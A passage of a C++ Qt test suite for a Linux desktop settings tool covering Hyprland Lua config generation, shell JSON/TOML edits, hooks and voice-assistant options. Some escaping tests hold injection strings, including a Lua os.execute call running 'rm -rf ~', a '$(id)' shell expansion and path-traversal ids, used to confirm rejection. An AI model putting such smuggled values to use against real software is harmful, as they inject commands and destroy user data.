#include <functional>
#include <QCryptographicHash>
#include <QDateTime>
#include <QDir>
#include <QDirIterator>
#include <QRegularExpression>
#include <QSet>
#include <QFile>
#include <QFileInfo>
#include <QJsonArray>
#include <QJsonDocument>
#include <QJsonObject>
#include <QTemporaryDir>
#include <QtTest>

#include <sys/stat.h>

#include "backend.h"
#include "hyprconf.h"
#include "monitorlayout.h"
#include "statewatcher.h"
#include "searchindex.h"
#include "store.h"
#include "theme.h"
#include "translator.h"

// A pretend system: every command the store runs is recorded, and answered
// from a table keyed by "program arg arg...".
struct FakeSystem {
    QStringList calls;
    // What each call was given on standard input, by call.
    QHash<QString, QByteArray> inputs;
    QHash<QString, ProcResult> answers;
    QString configErrorsAfterReload;
    bool reloaded = false;
    // Side effects a pretend command has, such as the files unsquashfs writes.
    std::function<void(const QString &, const QStringList &)> onRun;

    Exec exec() {
        return [this](const QString &program, const QStringList &args, int, const QByteArray &input) {
            const QString call = (QStringList{QFileInfo(program).fileName()} + args).join(' ');
            calls << call;
            if (onRun)
                onRun(QFileInfo(program).fileName(), args);
            if (!input.isEmpty())
                inputs[call] += input;
            if (call == "hyprctl reload")
                reloaded = true;
            if (call == "hyprctl configerrors") {
                ProcResult r{true, 0, reloaded ? configErrorsAfterReload.toUtf8() : QByteArray(), {}};
                return r;
            }
            for (auto it = answers.begin(); it != answers.end(); ++it)
                if (call == it.key())
                    return it.value();
            for (auto it = prefixAnswers.begin(); it != prefixAnswers.end(); ++it)
                if (call.startsWith(it.key()))
                    return it.value();
            return ProcResult{true, 0, {}, {}};
        };
    }
    void answer(const QString &call, const QByteArray &out, int code = 0) { answers.insert(call, ProcResult{true, code, out, {}}); }
    // For calls whose arguments are generated, such as a script.
    QHash<QString, ProcResult> prefixAnswers;
    void answerPrefix(const QString &prefix, const QByteArray &out) { prefixAnswers.insert(prefix, ProcResult{true, 0, out, {}}); }

    // Secrets saved on NetworkManager connections, as "uuid setting key value".
    QStringList secrets;
    QString secretError;
    SecretWriter secretWriter() {
        return [this](const QString &uuid, const QString &setting, const QString &key, const QString &value) {
            secrets << QStringList{uuid, setting, key, value}.join(' ');
            return secretError;
        };
    }
};

static QString readText(const QString &path) {
    QFile f(path);
    return f.open(QIODevice::ReadOnly) ? QString::fromUtf8(f.readAll()) : QString();
}

static void writeText(const QString &path, const QByteArray &data) {
    QDir().mkpath(QFileInfo(path).absolutePath());
    QFile f(path);
    QVERIFY(f.open(QIODevice::WriteOnly));
    f.write(data);
}

// A minimal ELF64 file: an AppImage's magic and a .upd_info section, which
// is all Settings reads of one.
static QByteArray fakeElf(const QByteArray &updateInfo, bool appImage = true) {
    const QByteArray names = QByteArray("\0.shstrtab\0.upd_info\0", 21);
    QByteArray file(64, '\0');
    file.replace(0, 4, "\x7f" "ELF");
    file[4] = 2; // 64-bit
    file[5] = 1; // little-endian
    file[6] = 1;
    if (appImage)
        file.replace(8, 3, QByteArray("AI\x02", 3));
    const quint64 namesAt = file.size();
    file += names;
    const quint64 infoAt = file.size();
    file += updateInfo + QByteArray(1, '\0');
    while (file.size() % 8)
        file += '\0';
    const quint64 tableAt = file.size();
    auto put16 = [&](int at, quint16 v) { qToLittleEndian(v, reinterpret_cast<uchar *>(file.data()) + at); };
    put16(0x3A, 64);
    put16(0x3C, 3);
    put16(0x3E, 1);
    qToLittleEndian(tableAt, reinterpret_cast<uchar *>(file.data()) + 0x28);
    auto section = [&](quint32 name, quint64 offset, quint64 size) {
        QByteArray s(64, '\0');
        qToLittleEndian(name, reinterpret_cast<uchar *>(s.data()));
        qToLittleEndian(offset, reinterpret_cast<uchar *>(s.data()) + 0x18);
        qToLittleEndian(size, reinterpret_cast<uchar *>(s.data()) + 0x20);
        return s;
    };
    file += section(0, 0, 0) + section(1, namesAt, names.size()) + section(11, infoAt, updateInfo.size() + 1);
    return file;
}

class DenTests : public QObject {
    Q_OBJECT

    Paths pathsIn(const QTemporaryDir &dir) {
        Paths p;
        p.config = dir.path() + "/config";
        p.state = dir.path() + "/state";
        p.reynard = dir.path() + "/reynard";
        p.home = dir.path() + "/home";
        p.downloads = dir.path() + "/home/Downloads";
        p.hyprland = true;
        return p;
    }

private slots:
    // ---- The generated Hyprland file ------------------------------------------
    void luaNestsOptionsAndSpellsKeysTheLuaWay() {
        QJsonObject state{{"hypr", QJsonObject{{"input:repeat_rate", 45}, {"input:touchpad:tap-to-click", false},
                                               {"general:resize_on_border", true}, {"input:sensitivity", 0.25}}}};
        const QString lua = Hypr::renderLua(state);
        QVERIFY(lua.contains("hl.config({"));
        QVERIFY(lua.contains("    repeat_rate = 45,"));
        QVERIFY(lua.contains("tap_to_click = false,"));
        QVERIFY(!lua.contains("tap-to-click"));
        QVERIFY(lua.contains("sensitivity = 0.25,"));
        QVERIFY(lua.indexOf("general = {") < lua.indexOf("input = {"));
    }

    void luaEscapesStringsAndDropsUnsafeNames() {
        QJsonObject state{
            {"hypr", QJsonObject{{"input:kb_layout", "us\"); os.execute(\"rm -rf ~"}, {"bad name", 1}}},
            {"monitors", QJsonObject{{"DP-1\"); os.execute(\"x", QJsonObject{{"mode", "preferred"}}},
                                     {"HDMI-A-1", QJsonObject{{"mode", "1920x1080@60"}, {"position", "0x0"}, {"scale", 1.5}}},
                                     {"DP-3", QJsonObject{{"mode", "evil"}}}}}};
        const QString lua = Hypr::renderLua(state);
        QVERIFY(lua.contains(R"(kb_layout = "us\"); os.execute(\"rm -rf ~",)"));
        QVERIFY(!lua.contains("bad name"));
        QVERIFY(!lua.contains("os.execute(\"x"));
        QVERIFY(!lua.contains("DP-3"));
        QVERIFY(lua.contains(R"(hl.monitor({ output = "HDMI-A-1", mode = "1920x1080@60", position = "0x0", scale = 1.5 }))"));
    }

    void luaWritesDisabledMonitorsAndGestures() {
        QJsonObject state{{"monitors", QJsonObject{{"eDP-1", QJsonObject{{"disabled", true}}}}},
                          {"gestures", QJsonObject{{"disableDefaults", true}}}};
        const QString lua = Hypr::renderLua(state);
        QVERIFY(lua.contains(R"(hl.monitor({ output = "eDP-1", disabled = true }))"));
        QVERIFY(lua.contains(R"(hl.gesture({ fingers = 3, direction = "left", action = "unset" }))"));
        QVERIFY(lua.contains(R"(hl.gesture({ fingers = 4, direction = "down", action = "unset" }))"));
        QVERIFY(lua.contains(R"(hl.gesture({ fingers = 4, direction = "up", action = "unset" }))"));
        QVERIFY(!lua.contains("hl.config"));
    }

    // Turning off gaps with Reynard's toggle still works with a gap set here,
    // though this file loads after the toggles.
    void optionsAToggleAlsoSetsGiveWayToIt() {
        QJsonObject state{{"hypr", QJsonObject{{"general:gaps_in", 4}, {"general:border_size", 3},
                                               {"decoration:shadow:enabled", true}, {"input:repeat_rate", 40}}}};
        const QString lua = Hypr::renderLua(state);
        const int gaps = lua.indexOf("if not den_toggle(\"window-no-gaps\") then");
        QVERIFY(gaps > 0);
        QVERIFY(lua.indexOf("gaps_in = 4,") > gaps);
        QVERIFY(lua.indexOf("border_size = 3,") > gaps);
        // Options no toggle touches are set as they are, before the guards.
        QVERIFY(lua.indexOf("enabled = true,") < gaps);
        QVERIFY(lua.indexOf("repeat_rate = 40,") < gaps);
        QVERIFY(lua.contains("io.open(den_toggles .. name .. \".lua\", \"r\")"));
        QVERIFY(!Hypr::renderLua(QJsonObject{{"hypr", QJsonObject{{"input:repeat_rate", 40}}}}).contains("den_toggle"));
    }

    void parsesHyprctlOptions() {
        QCOMPARE(Hypr::parseOption(R"({"option":"a","int":40,"set":true})"), QVariant(40));
        QCOMPARE(Hypr::parseOption(R"({"option":"a","float":0.4,"set":true})").toDouble(), 0.4);
        QCOMPARE(Hypr::parseOption(R"({"option":"a","bool":true})"), QVariant(true));
        QCOMPARE(Hypr::parseOption(R"({"option":"a","css":"2222"})"), QVariant(2));
        QCOMPARE(Hypr::parseOption(R"({"option":"a","css":"10101010"})"), QVariant(10));
        QCOMPARE(Hypr::parseOption(R"({"option":"a","str":"[[EMPTY]]"})").toString(), QString());
        QCOMPARE(Hypr::parseOption(R"({"option":"a","str":"us,ara"})").toString(), QString("us,ara"));
    }

    void keyboardOptionsKeepWhatTheyDoNotOwn() {
        QCOMPARE(Hypr::replaceKbOption("compose:ralt,grp:alts_toggle", {"grp:"}, "grp:alt_shift_toggle"),
                 QString("compose:ralt,grp:alt_shift_toggle"));
        QCOMPARE(Hypr::replaceKbOption("compose:ralt,ctrl:nocaps", {"caps:", "ctrl:nocaps"}, ""), QString("compose:ralt"));
        QCOMPARE(Hypr::replaceKbOption("", {"compose:"}, "compose:caps"), QString("compose:caps"));
        QCOMPARE(Hypr::findKbOption("grp_led:scroll,grp:caps_toggle", {"grp:"}), QString("grp:caps_toggle"));
    }

    // ---- Writing through the store ----------------------------------------------
    void hyprSettingWritesTheManagedFileAndReloads() {
        QTemporaryDir dir;
        FakeSystem sys;
        sys.answer("hyprctl -j getoption input:repeat_rate", R"({"option":"input:repeat_rate","int":45})");
        writeText(dir.path() + "/config/hypr/hyprland.lua", "require(\"default.hypr.reynard\")\n");
        Store store(pathsIn(dir), sys.exec());

        QCOMPARE(store.write("keyboard.repeatRate", 45), QString());
        QVERIFY(readText(store.managedLuaPath()).contains("repeat_rate = 45,"));
        QVERIFY(sys.calls.contains("hyprctl reload"));
        QCOMPARE(store.managedState().value("hypr").toObject().value("input:repeat_rate").toInt(), 45);
        // hyprland.lua now loads the file, once, and was backed up first.
        const QString main = readText(dir.path() + "/config/hypr/hyprland.lua");
        QCOMPARE(main.count("require(\"hypr.den\")"), 1);
        QCOMPARE(QDir(dir.path() + "/config/hypr").entryList({"hyprland.lua.bak.*"}).size(), 1);
        QCOMPARE(store.write("keyboard.repeatRate", 50), QString());
        QCOMPARE(readText(dir.path() + "/config/hypr/hyprland.lua").count("require(\"hypr.den\")"), 1);
    }

    void hyprRejectionIsRolledBack() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.write("keyboard.repeatRate", 45), QString());
        const QString before = readText(store.managedLuaPath());

        sys.reloaded = false;
        sys.configErrorsAfterReload = store.managedLuaPath() + ":5: unknown config key 'input.repeat_rate'";
        const QString error = store.write("keyboard.repeatRate", 55);
        QVERIFY(error.contains("Hyprland rejected"));
        QCOMPARE(readText(store.managedLuaPath()), before);
        QCOMPARE(store.managedState().value("hypr").toObject().value("input:repeat_rate").toInt(), 45);
    }

    void resetHandsTheOptionBack() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.write("desktop.gapsInner", 8), QString());
        QCOMPARE(store.resetHypr(store.setting("desktop.gapsInner")->hyprOption), QString());
        QVERIFY(!readText(store.managedLuaPath()).contains("gaps_in"));
    }

    void managedStateKeepsKeysItDoesNotKnow() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        writeText(store.statePath(), R"({"monitorsSchema":3,"hypr":{}})");
        QCOMPARE(store.write("desktop.borderSize", 3), QString());
        QCOMPARE(store.managedState().value("monitorsSchema").toInt(), 3);
    }

    void writesAreValidated() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        QVERIFY(store.write("keyboard.repeatRate", 500).contains("between"));
        QVERIFY(store.write("keyboard.repeatRate", "fast").contains("number"));
        QVERIFY(store.write("appearance.corners", "wobbly").contains("not one of"));
        QVERIFY(store.write("no.such", 1).contains("Unknown"));
        QVERIFY(store.write("keyboard.layouts", "us;rm").contains("xkb"));
        QVERIFY(store.write("general.hostname", "-bad name").contains("letters"));
        QVERIFY(store.write("general.hostname", "workshop-").contains("letters"));
        QCOMPARE(store.write("general.hostname", "workshop"), QString());
        QCOMPARE(sys.calls.last(), QString("reynard-setup-hostname workshop"));
        QVERIFY(!readText(store.managedLuaPath()).contains("rm"));
    }

    void layoutsKeepTheirVariants() {
        QTemporaryDir dir;
        FakeSystem sys;
        sys.answer("hyprctl -j getoption input:kb_layout", R"({"str":"us,de"})");
        sys.answer("hyprctl -j getoption input:kb_variant", R"({"str":"intl,nodeadkeys"})");
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.write("keyboard.layouts", "de,fr"), QString());
        const QJsonObject hypr = store.managedState().value("hypr").toObject();
        QCOMPARE(hypr.value("input:kb_layout").toString(), QString("de,fr"));
        QCOMPARE(hypr.value("input:kb_variant").toString(), QString("nodeadkeys,"));
    }

    void boolsWriteThroughReynardCommands() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.write("desktop.barVisible", "false"), QString());
        QVERIFY(sys.calls.contains("reynard-toggle-bar on"));
        QCOMPARE(store.write("lock.screensaver", true), QString());
        QVERIFY(sys.calls.contains("reynard-toggle screensaver-off off"));
        QCOMPARE(store.write("appearance.animations", false), QString());
        QVERIFY(sys.calls.contains("reynard-toggle-animations off"));
        QCOMPARE(store.write("appearance.blur", false), QString());
        QVERIFY(sys.calls.contains("reynard-toggle-blur off"));
        sys.answer("reynard-hyprland-window-opacity", "glassy: 75%\nactive: 98.5%\ninactive: 96%\n");
        QCOMPARE(store.read("appearance.opacityActive").toDouble(), 98.5);
        QCOMPARE(store.write("appearance.opacityActive", 90.5), QString());
        QVERIFY(sys.calls.contains("reynard-hyprland-window-opacity active 90.5"));
        QCOMPARE(store.write("appearance.opacityGlassy", 100), QString());
        QVERIFY(sys.calls.contains("reynard-hyprland-window-opacity glassy 100"));
    }

    void commandFailuresAreReported() {
        QTemporaryDir dir;
        FakeSystem sys;
        sys.answers.insert("powerprofilesctl set performance", ProcResult{true, 1, {}, "Unknown profile\n"});
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.write("power.profile", "performance"), QString("Unknown profile"));
    }

    void flagsReadFromReynardState() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.read("desktop.barVisible"), QVariant(true));
        writeText(dir.path() + "/state/reynard/toggles/bar-off", "");
        QCOMPARE(store.read("desktop.barVisible"), QVariant(false));
        writeText(dir.path() + "/state/reynard/toggles/hypr/no-animations.lua", "");
        QCOMPARE(store.read("appearance.animations"), QVariant(false));
    }

    // ---- The shell's JSON ------------------------------------------------------------
    void idleTimesEditShellJsonInPlace() {
        QTemporaryDir dir;
        FakeSystem sys;
        writeText(dir.path() + "/reynard/config/reynard/shell.json", R"({"idle":{"screensaver":150,"lock":300}})");
        writeText(dir.path() + "/config/reynard/shell.json", "{\n  \"bar\": {\n    \"position\": \"top\"\n  },\n  \"version\": 1\n}\n");
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.read("lock.lockAfter").toInt(), 300); // from Reynard's defaults
        QCOMPARE(store.write("lock.lockAfter", 900), QString());
        QCOMPARE(store.read("lock.lockAfter").toInt(), 900);
        const QString text = readText(dir.path() + "/config/reynard/shell.json");
        QVERIFY(text.contains("\n  \"bar\": {\n    \"position\": \"top\""));
        QVERIFY(text.contains("\"lock\": 900"));
        QCOMPARE(store.read("lock.screensaverAfter").toInt(), 150);
    }

    void lockScreenSettingsTakeTheShellsDefaults() {
        QTemporaryDir dir;
        FakeSystem sys;
        writeText(dir.path() + "/reynard/config/reynard/shell.json", R"({"idle":{"screensaver":150,"lock":300}})");
        writeText(dir.path() + "/config/reynard/shell.json", R"({"version":1,"lock":{"blur":0.35,"power":false}})");
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.read("lock.blur").toInt(), 35);
        QCOMPARE(store.read("lock.power").toBool(), false);
        QCOMPARE(store.read("lock.media").toBool(), true);
        QCOMPARE(store.read("lock.screenOff").toInt(), 30);
        QCOMPARE(store.read("lock.sleep").toInt(), 0);
        // A hint is one line, and 0 means never, not the default.
        QCOMPARE(store.write("lock.hint", "  the first\ncat  "), QString());
        QCOMPARE(store.read("lock.hint").toString(), QString("the first cat"));
        QCOMPARE(store.write("lock.screenOff", 0), QString());
        QCOMPARE(store.read("lock.screenOff").toInt(), 0);
        QVERIFY(!store.write("lock.sleep", 7).isEmpty());
        QCOMPARE(store.write("lock.blur", 0), QString());
        QCOMPARE(store.read("lock.blur").toInt(), 0);
        // The login screen hears of a new shape too.
        QCOMPARE(store.read("lock.pictureShape").toString(), QString("theme"));
        QCOMPARE(store.write("lock.pictureShape", "circle"), QString());
        QVERIFY(sys.calls.contains("reynard-theme-set-splash"));
        QVERIFY(!store.write("lock.pictureShape", "star").isEmpty());
        QCOMPARE(store.read("lock.power").toBool(), false);
    }

    void shellTomlKeepsEverythingElse() {
        const QString text = "# my look\n[font]\nbase-size = 14 # bigger\n\n[bar]\nbackground = \"#000\" # dark\nsize-horizontal = 30\n";
        QCOMPARE(Store::tomlValue(text, "bar", "size-horizontal"), QString("30"));
        QCOMPARE(Store::tomlValue(text, "font", "base-size"), QString("14"));
        QCOMPARE(Store::tomlValue(text, "bar", "background"), QString("\"#000\""));
        QCOMPARE(Store::tomlValue(text, "spacing", "scale"), QString());

        // Changed in place, added to its table, or a table of its own.
        QString next = Store::withTomlValue(text, "bar", "size-horizontal", "24");
        QCOMPARE(next, QString(text).replace("size-horizontal = 30", "size-horizontal = 24"));
        next = Store::withTomlValue(text, "font", "weight", "\"bold\"");
        QVERIFY(next.contains("[font]\nbase-size = 14 # bigger\nweight = \"bold\"\n\n[bar]"));
        next = Store::withTomlValue(text, "spacing", "scale", "1.25");
        QVERIFY(next.startsWith(text));
        QVERIFY(next.endsWith("\n[spacing]\nscale = 1.25\n"));
        // An empty value takes the line out, handing it back to the theme.
        QCOMPARE(Store::withTomlValue(text, "bar", "size-horizontal", ""),
                 QString(text).remove("size-horizontal = 30\n"));
        QCOMPARE(Store::withTomlValue("", "bar", "size-horizontal", "28"), QString("[bar]\nsize-horizontal = 28\n"));
    }

    void barSizesLiveInShellToml() {
        QTemporaryDir dir;
        FakeSystem sys;
        writeText(dir.path() + "/state/reynard/current/theme/shell.toml", "[bar]\nsize-horizontal = 26\n");
        writeText(dir.path() + "/config/reynard/shell.toml", "[font]\nbase-size = 14\n");
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.read("bar.height").toInt(), 26); // the theme's
        QCOMPARE(store.write("bar.height", 32), QString());
        QCOMPARE(store.read("bar.height").toInt(), 32);
        QCOMPARE(readText(dir.path() + "/config/reynard/shell.toml"),
                 QString("[font]\nbase-size = 14\n\n[bar]\nsize-horizontal = 32\n"));
        QCOMPARE(store.write("bar.backgroundAlpha", 0.85), QString());
        QVERIFY(readText(dir.path() + "/config/reynard/shell.toml").contains("background-alpha = 0.85\n"));
        QVERIFY(store.write("bar.height", 400).contains("between"));
    }

    // A widget's option is set on the instance the page shows, by placement.
    void barWidgetOptionsGoThroughReynardBar() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.act("bar.setOption", {"reynard.indicators", "alwaysShow", "true", "centerBegin", 1}), QString());
        QVERIFY(sys.calls.contains("reynard-bar set reynard.indicators alwaysShow true --json --section centerBegin --index 1"));
        QCOMPARE(store.act("bar.setOption", {"reynard.clock", "format", "\"HH:mm\"", "", 0}), QString());
        QVERIFY(sys.calls.contains("reynard-bar set reynard.clock format \"HH:mm\" --json"));
        const int before = sys.calls.size();
        QVERIFY(!store.act("bar.setOption", {"reynard.clock", "format", "not json", "", 0}).isEmpty());
        QVERIFY(!store.act("bar.setOption", {"../x", "format", "1", "", 0}).isEmpty());
        QVERIFY(!store.act("bar.setOption", {"reynard.clock", "--json", "1", "", 0}).isEmpty());
        QCOMPARE(sys.calls.size(), before);
    }

    void aDictationModelIsDownloadedOnlyWhenItIsMissing() {
        QTemporaryDir dir;
        FakeSystem sys;
        QStringList launched;
        writeText(dir.path() + "/reynard/bin/reynard-dictation-model", "#!/bin/sh\n");
        QFile::setPermissions(dir.path() + "/reynard/bin/reynard-dictation-model", QFile::ReadOwner | QFile::WriteOwner | QFile::ExeOwner);
        Store store(pathsIn(dir), sys.exec());
        store.setLauncher([&](const QString &, const QStringList &args) {
            launched << args.join(' ');
            return true;
        });
        sys.answer("reynard-dictation-model --path medium", "/usr/share/voxtype/models/medium.gguf\n");
        sys.answer("reynard-dictation-model --path high", "", 1);
        QCOMPARE(store.write("dictation.model", "medium"), QString());
        QVERIFY(sys.calls.contains("reynard-dictation-model medium"));
        QVERIFY(launched.isEmpty());
        QCOMPARE(store.write("dictation.model", "high"), QString());
        QCOMPARE(launched, QStringList{"high"});
        QVERIFY(!store.act("dictation.remove", {"medium"}).isEmpty());
    }

    void jillVoiceAndScreenSettings() {
        QTemporaryDir dir;
        FakeSystem sys;
        QStringList launched;
        writeText(dir.path() + "/reynard/bin/reynard-jill-voice", "#!/bin/sh\n");
        QFile::setPermissions(dir.path() + "/reynard/bin/reynard-jill-voice",
                              QFile::ReadOwner | QFile::WriteOwner | QFile::ExeOwner);
        Store store(pathsIn(dir), sys.exec());
        store.setLauncher([&](const QString &, const QStringList &args) {
            launched << args.join(' ');
            return true;
        });

        // Only the five known voice names are accepted.
        QVERIFY(!store.act("jill.hear", {"evil"}).isEmpty());
        QVERIFY(!store.act("jill.hear", {""}).isEmpty());
        QVERIFY(!store.write("jill.voice", "evil").isEmpty());
        QVERIFY(launched.isEmpty());
        QCOMPARE(store.act("jill.hear", {"ivy"}), QString());
        QCOMPARE(launched.takeFirst(), QString("--hear ivy"));

        // Agreeing launches the download detached with --agree.
        QCOMPARE(store.act("jill.download", {}), QString());
        QCOMPARE(launched.takeFirst(), QString("willow --agree"));
        QVERIFY(!store.act("jill.download", {"unexpected"}).isEmpty());
        QVERIFY(launched.isEmpty());

        // Toggling screen keeps every other key in jill.json and defaults to off.
        const QString file = dir.path() + "/config/reynard/jill.json";
        writeText(file, "{\n  \"agent\": \"claude\",\n  \"voice\": \"olive\"\n}\n");
        QCOMPARE(store.read("jill.screen"), QVariant(false));
        QCOMPARE(store.write("jill.screen", true), QString());
        QCOMPARE(store.read("jill.screen"), QVariant(true));
        const QJsonObject json = QJsonDocument::fromJson(readText(file).toUtf8()).object();
        QCOMPARE(json.value("agent").toString(), QString("claude"));
        QCOMPARE(json.value("voice").toString(), QString("olive"));
        QCOMPARE(json.value("screen").toBool(), true);
        QCOMPARE(store.write("jill.speak", "always"), QString());
        QVERIFY(sys.calls.contains("reynard-jill-voice --speak always"));

        // New settings default cleanly, preserve other keys, and reject invalid history_days.
        QCOMPARE(store.read("jill.keepListening"), QVariant(true));
        QCOMPARE(store.read("jill.approveAloud"), QVariant(true));
        QCOMPARE(store.read("jill.memory"), QVariant(true));
        QCOMPARE(store.read("jill.memoryAsk"), QVariant(true));
        QCOMPARE(store.read("jill.ask"), QVariant(QString("major")));
        QCOMPARE(store.read("jill.historyDays"), QVariant(90));
        QVERIFY(!store.write("jill.historyDays", 45).isEmpty());
        QVERIFY(!store.write("jill.historyDays", -1).isEmpty());
        QCOMPARE(store.write("jill.historyDays", 0), QString());
        QCOMPARE(store.read("jill.historyDays"), QVariant(0));
        QCOMPARE(store.write("jill.keepListening", false), QString());
        QCOMPARE(store.write("jill.ask", "strict"), QString());
        const QJsonObject kept = QJsonDocument::fromJson(readText(file).toUtf8()).object();
        QCOMPARE(kept.value("agent").toString(), QString("claude"));
        QCOMPARE(kept.value("voice").toString(), QString("olive"));
        QCOMPARE(kept.value("screen").toBool(), true);
        QCOMPARE(kept.value("keep_listening").toBool(), false);
        QCOMPARE(kept.value("ask").toString(), QString("strict"));
        QCOMPARE(kept.value("history_days").toInt(-1), 0);

        // Bad memory and job ids are refused before starting jill.
        sys.calls.clear();
        for (const QString &bad : {QString(), QString("0"), QString("-1"), QString("abc"), QString("12;x")})
            QVERIFY(!store.act("jill.memoryDelete", {bad}).isEmpty());
        for (const QString &bad : {QString(), QString("../x"), QString("-bad"), QString("Bad1")}) {
            QVERIFY(!store.act("jill.jobPause", {bad}).isEmpty());
            QVERIFY(!store.act("jill.jobResume", {bad}).isEmpty());
            QVERIFY(!store.act("jill.jobDelete", {bad}).isEmpty());
        }
        QVERIFY(sys.calls.isEmpty());
        QCOMPARE(store.act("jill.memoryDelete", {"12"}), QString());
        QCOMPARE(store.act("jill.jobPause", {"abc123"}), QString());
        QVERIFY(sys.calls.contains("jill memory delete 12"));
        QVERIFY(sys.calls.contains("jill jobs pause abc123"));
    }

    void screenshotFolderIsReadAtTheNextLogin() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        const QString file = dir.path() + "/config/uwsm/env.d/60-den";
        QCOMPARE(store.write("general.screenshotDir", "/home/me/Shots"), QString());
        QCOMPARE(store.read("general.screenshotDir").toString(), QString("/home/me/Shots"));
        QVERIFY(readText(file).contains("\nexport REYNARD_SCREENSHOT_DIR=\"/home/me/Shots\"\n"));
        QCOMPARE(store.write("general.screenrecordDir", "/home/me/Videos"), QString());
        QVERIFY(readText(file).contains("REYNARD_SCREENSHOT_DIR="));
        // Nothing a shell would expand or end the line with.
        QVERIFY(!store.write("general.screenshotDir", "/home/$(id)").isEmpty());
        QVERIFY(!store.write("general.screenshotDir", "relative").isEmpty());
        QCOMPARE(store.write("general.screenshotDir", ""), QString());
        QCOMPARE(store.write("general.screenrecordDir", ""), QString());
        QVERIFY(!QFile::exists(file));
    }

    void keyboardModelsAndVariantsComeFromXkb() {
        if (!QFile::exists("/usr/share/X11/xkb/rules/base.lst"))
            QSKIP("xkb's rules aren't installed");
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        const QVariantList models = store.list("keyboardModels").toList();
        QVERIFY(std::any_of(models.begin(), models.end(), [](const QVariant &m) {
            return m.toMap().value("value") == "pc105" && !m.toMap().value("text").toString().isEmpty();
        }));
        // Layouts and variants live in other sections.
        QVERIFY(std::none_of(models.begin(), models.end(), [](const QVariant &m) { return m.toMap().value("value") == "us"; }));
        QVERIFY(!store.list("keyboardVariants").toList().isEmpty());
    }

    void hooksListAndUseReynardsExamples() {
        QTemporaryDir dir;
        FakeSystem sys;
        writeText(dir.path() + "/config/reynard/hooks/theme-set.d/notify.sample", "echo hi\n");
        writeText(dir.path() + "/config/reynard/hooks/theme-set.d/mine", "echo mine\n");
        Store store(pathsIn(dir), sys.exec());
        QVariantList items;
        QStringList types;
        for (const QVariant &t : store.list("hooks").toList()) {
            const QString type = t.toMap().value("type").toString();
            types.append(type);
            if (type == "theme-set")
                items = t.toMap().value("items").toList();
        }
        QCOMPARE(items.size(), 2);
        QCOMPARE(store.act("hook.use", {"theme-set", "notify.sample"}), QString());
        QVERIFY(QFileInfo(dir.path() + "/config/reynard/hooks/theme-set.d/notify").isExecutable());
        QCOMPARE(store.act("hook.stopUsing", {"theme-set", "notify.sample"}), QString());
        QVERIFY(!QFile::exists(dir.path() + "/config/reynard/hooks/theme-set.d/notify"));
        QVERIFY(!store.act("hook.remove", {"theme-set", "notify.sample"}).isEmpty());
        QCOMPARE(store.act("hook.remove", {"theme-set", "mine"}), QString());
        QVERIFY(!store.act("hook.remove", {"theme-set", "../../hypr/hyprland.lua"}).isEmpty());
        QVERIFY(!store.act("hook.remove", {"../x", "mine"}).isEmpty());
    }

    void brokenShellJsonIsNeverOverwritten() {
        QTemporaryDir dir;
        FakeSystem sys;
        writeText(dir.path() + "/config/reynard/shell.json", "{ \"bar\": ");
        Store store(pathsIn(dir), sys.exec());
        QVERIFY(store.write("lock.lockAfter", 600).contains("syntax error"));
        QCOMPARE(readText(dir.path() + "/config/reynard/shell.json"), QString("{ \"bar\": "));
    }

    // ---- Parsers --------------------------------------------------------------------------
    void wifiListIsDedupedAndSorted() {
        const QVariantList n = Store::parseWifi("  :Cafe:40:WPA2\n*:Home\\:5G:70:WPA2\n  :Cafe:80:WPA2\n  ::90:--\n  :Open:60:--\n");
        QCOMPARE(n.size(), 3);
        QCOMPARE(n[0].toMap()["ssid"].toString(), QString("Home:5G"));
        QCOMPARE(n[1].toMap()["ssid"].toString(), QString("Cafe"));
        QCOMPARE(n[1].toMap()["signal"].toInt(), 80);
        QCOMPARE(n[2].toMap()["security"].toString(), QString());
    }

    void keybindingsAndLayoutsParse() {
        const QVariantList b = Store::parseKeybindings("SUPER + K          → Keybindings\nnoise\nSUPER SHIFT + F    → File manager\n");
        QCOMPARE(b.size(), 2);
        QCOMPARE(b[1].toMap()["keys"].toString(), QString("SUPER SHIFT + F"));
        const QVariantList l = Store::parseXkbLayouts("! model\n  pc105 Generic\n\n! layout\n  us   English (US)\n  custom  A custom one\n  ara  Arabic\n\n! variant\n  intl us: X\n");
        QCOMPARE(l.size(), 2);
        QCOMPARE(l[0].toMap()["code"].toString(), QString("ara"));
        QCOMPARE(Store::parsePercent("Volume: front-left: 52428 /  80% / -5.81 dB"), 80);
    }

    void jsonIsReindentedToTwoSpaces() {
        QCOMPARE(Store::reindentJson("{\n    \"a\": {\n        \"b\": 1\n    }\n}\n"), QString("{\n  \"a\": {\n    \"b\": 1\n  }\n}\n"));
        QCOMPARE(Store::reindentJson("{\n    \"a\": [\n    ],\n    \"b\": {\n    }\n}"), QString("{\n  \"a\": [],\n  \"b\": {}\n}"));
    }

    void lastDisplayCannotBeTurnedOff() {
        QTemporaryDir dir;
        FakeSystem sys;
        sys.answer("hyprctl -j monitors all", R"([{"name":"DP-1"}])");
        Store store(pathsIn(dir), sys.exec());
        QVERIFY(store.act("monitor.apply", {"DP-1", QVariantMap{{"disabled", true}}}).contains("only display"));
        QVERIFY(!readText(store.managedLuaPath()).contains("disabled"));
        sys.answer("hyprctl -j monitors all", R"([{"name":"DP-1"},{"name":"HDMI-A-1"}])");
        QCOMPARE(store.act("monitor.apply", {"DP-1", QVariantMap{{"disabled", true}}}), QString());
